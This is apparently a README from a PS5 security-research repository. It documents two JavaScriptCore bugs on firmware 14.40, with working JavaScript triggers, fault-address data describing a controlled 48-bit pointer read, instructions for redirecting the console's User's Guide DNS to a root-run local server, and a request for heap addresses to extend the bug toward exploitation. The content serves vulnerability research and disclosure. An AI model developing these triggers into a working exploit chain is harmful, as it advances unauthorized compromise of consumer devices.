# PS5 14.40 — two live JSC bugs (retail console tested)

Two JavaScriptCore memory-safety bugs that **reproduce on a retail PS5 running
firmware 14.40** (26.08-14.40.00) via the User's Guide WebView.

Everything here was tested on the retail console first. No emulator, no desktop
WebKit build, no source-only inference is used as the proof. (ASan builds and
source diffs were used only to find the sites; the results below are console
beacons.)

- Firmware: **26.08-14.40.00**
- WebKit string: 616.1.27.211.1 (Sony's published `WebKit_1400.zip`)
- JIT (DFG/FTL), WebGL, WebAudio, WebAssembly: off on console — neither bug needs them.

This is not a jailbreak and not an exploit chain. One bug is a null-deref
crash; the other gives a **controlled 48-bit pointer dereference** and still
needs an address leak to go further.

→ **Detailed guide: [GUIDE.md](GUIDE.md)** — mechanism, trigger walkthrough, controlled-pointer data, verify steps.

---

## Bug 1 — Proxy handler-traps-cache null dereference

- Upstream: WebKit bug 323085, fix `731652af` ("Fix Structure transition wrong
  checking issues", 2026-09-01).
- Site: `JSC::ProxyObject::getHandlerTrap` →
  `ProxyObject::isHandlerTrapsCacheValid` lacks the `hasMonoProto()`
  precondition; `asObject(handler->getPrototypeDirect())` on a poly-proto
  handler whose prototype is `null` dereferences `asObject(jsNull)`.

### Trigger (probe: `document/en/ps5/probes/p994.html`)

```js
function makePolyProtoObject() {
    function foo() { class C { constructor() { this._field = 42; } } return new C; }
    for (let i = 0; i < 15; ++i) foo();
    return foo();
}
const handler = makePolyProtoObject();
Object.setPrototypeOf(handler, Object.prototype);
handler.get = (t, k) => "got " + k;
const proxy = new Proxy({}, handler);
proxy.foo;
Object.setPrototypeOf(handler, null);
proxy.foo;   // crash
```

### Result on retail 14.40

The page dies at `proxy.foo`; the console shows its WebContent crash banner
("not enough free system memory" is the same banner for any WebContent death
on PS5 — it is not an OOM indication when the probe is tiny).
Last beacon sent: `P994-START` (no `P994-AFTER`).

This one is **crash-only** (fixed low address `0x2`). Its value is as a
liveness oracle: 14.40 does not contain the September 2026 JSC fixes.

---

## Bug 2 — ErrorInstance::computeErrorInfo GC re-entrancy

- Upstream: WebKit bug 267785, fix `00592216a6` (2024-03-16), "Fix Re-entrancy
  in ErrorInstance::computeErrorInfo".
- Site: `ErrorInstance::computeErrorInfo()` has no `DeferGC`.
- The missing guard is present in the tree shipped for 14.40.

### Trigger (probe: `document/en/ps5/probes/p992.html`)

```js
const N = 100;
const error = (new Function(
  "return (function () { arguments.callee.displayName = 'a'.repeat(0x100000) + 'b'; ".repeat(N)
  + "return new Error();" + " })();".repeat(N)))();
error.stack;   // dies here
```

### Result on retail 14.40

Beacons: `P992-START` → `P992-ERRMADE` → page dies. Never reaches `P992-STACK`.

**Control** (`p997.html`): identical 100 x 1 MB displayName rope, but does not
read `.stack`. On the same console it survives:

```
P997-START
P997-ERRMADE made (no stack read)
P997-STILL ALIVE 2s later
P997-DONE p997-complete
```

So the death is tied to the stack materialisation, not to the ~100 MB of
strings. (A plain 100 MB allocation is fine.)

### Controlled pointer

On the runner used for local ASan triage the fault address follows the string
contents: the 6 bytes at offset 8..13 of the 8-bit string data become the
pointer read during rope resolution (`JSRopeString::resolveToBuffer`).

```
'a' * N               ->  0x616161616161
'b' * N               ->  0x626262626262
'ab' * N              ->  0x626162616261
'abcd' * N            ->  0x626164636261
ASCII ramp (0x40+i&0x3f) -> 0x4d4c4b4a4948   (offset 8..13: H I J K L M)
u8[8..13] = 00 00 b0 01 10 00  ->  SEGV at 0x001001b00000
```

i.e. `resolveToBuffer` copies from an attacker-chosen 48-bit address into the
stack string — an arbitrary-read primitive **if** that address is mapped.

### What is still missing

An address. We tried the JSC heap chunks the 14.00/14.10 Kraken chain
hard-codes (`0x1001b00000`, `0x1000100000`, …) and ten in-window guesses
(`0x1001000000` … `0x1002000000`); every one died on 14.40. The 14.40 heap
layout differs.

No leak candidate found so far: FontFace UAF and Canvas `getContext` UAF are
patched on 14.40; the uninitialised-read candidates we checked did not surface
bytes to JS.

**If you have any 14.40 heap pointer / chunk address / pointer dump from a
probe or log, please open an issue.**

---

## How to test on your PS5

Tested via the PS5's User's Guide WebView (the only browser surface without
devkit).

1. Put a computer on the same LAN as the PS5.
2. From this repo, run the bundled server as root (it needs UDP 53 and TCP 443):

   ```sh
   sudo python3 serve.py
   ```

   It prints your LAN IP and serves this folder over HTTPS with a self-signed
   certificate (generated on first run) and answers DNS for
   `manuals.playstation.net` with that IP.
3. On the PS5: **Settings → Network → Set Up Internet Connection → your
   network → Options → Advanced Settings → DNS Settings → Manual**.
   Primary DNS = the PC's IP (printed by the script), secondary `0.0.0.0`.
4. Open **User's Guide** (Settings → Guide & Tips, Health & Safety, and Other
   Information → User's Guide). Accept the certificate prompt if it appears.
5. The menu page loads. Press the buttons:

   - **Bug 1 — p994** — expect the page to die (crash banner). If it survives,
     the fix is present.
   - **Bug 2 — p992** — expect the page to die after `P992-ERRMADE` (you will
     see the log text freeze there).
   - **Control — p997** — safe; shows `P997-STILL ALIVE` and `P997-DONE`.
6. Watch the server console for `/beacon/P...` lines (or the page's own log).

To reset: set the PS5 DNS back to Automatic.

### Notes

- Static only; no kernel exploit, no payload.
- The probes are plain HTML+JS; the server only serves files and logs beacons.
- Files: `document/en/ps5/index.html` (menu), `document/en/ps5/probes/*.html`.

## Credits / references

- Upstream fixes: `731652af` (bug 323085), `00592216a6` (bug 267785).
- JSC heap-chunk address list tried: from the public 14.00/14.10 research
  (Kraken chain).
